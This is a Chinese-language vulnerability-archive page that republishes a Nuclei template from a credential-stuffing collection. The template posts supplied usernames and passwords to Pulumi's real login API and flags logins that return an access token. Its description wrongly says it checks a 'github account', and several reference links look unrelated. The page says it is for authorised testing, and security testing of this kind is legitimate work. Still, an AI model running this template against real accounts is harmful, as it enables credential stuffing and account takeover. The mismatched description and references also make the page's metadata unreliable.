---
title: 'pulmi-login-check: pulmi.com Login Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: pulmi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/pulmi-login-check.yaml
biupoc_url: https://poc.biu.life/ti/Lz8QTY238QX1AplV5QK7MmqWYguKkqjHjePzu-lk2SFTdgzCqrT6O-duB_5WJNS_Qb6y7yWNWanu
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://start.pulmi.padam.io/
---

# pulmi-login-check: pulmi.com Login Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Lz8QTY238QX1AplV5QK7MmqWYguKkqjHjePzu-lk2SFTdgzCqrT6O-duB_5WJNS_Qb6y7yWNWanu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：pulmi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid github account.

## PoC

```yaml
id: pulmi-login-check

info:
  name: pulmi.com Login Check
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid github account.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  metadata:
    max-request: 1
  tags: cloud,creds-stuffing,login-check,pulmi,vuln

self-contained: true

http:
  - raw:
      - |
        POST https://api.pulumi.com/api/console/email/login HTTP/1.1
        Host: api.pulumi.com
        Content-Type: application/json
        Origin: https://app.pulumi.com
        Referer: https://app.pulumi.com/

        {"emailOrLogin":"{{username}}","password":"{{password}}"}

    extractors:
      - type: dsl
        dsl:
          - username
          - password

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - pulumiAccessToken
          - userInfo

      - type: status
        status:
          - 200
# digest: 490a00463044022024457f2748577435cfe2fa8b08eaf1a549d81de394ac26fa8979c4cf5cfce3c3022068c98ce9a7320b2a712913d6121466e922a371044fce9992cb5e0efa382f0fe3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pulmi-login-check-pulmi-com-login-check.yaml`](../../pocs/2025/2025_pulmi-login-check-pulmi-com-login-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/pulmi-login-check.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://start.pulmi.padam.io/
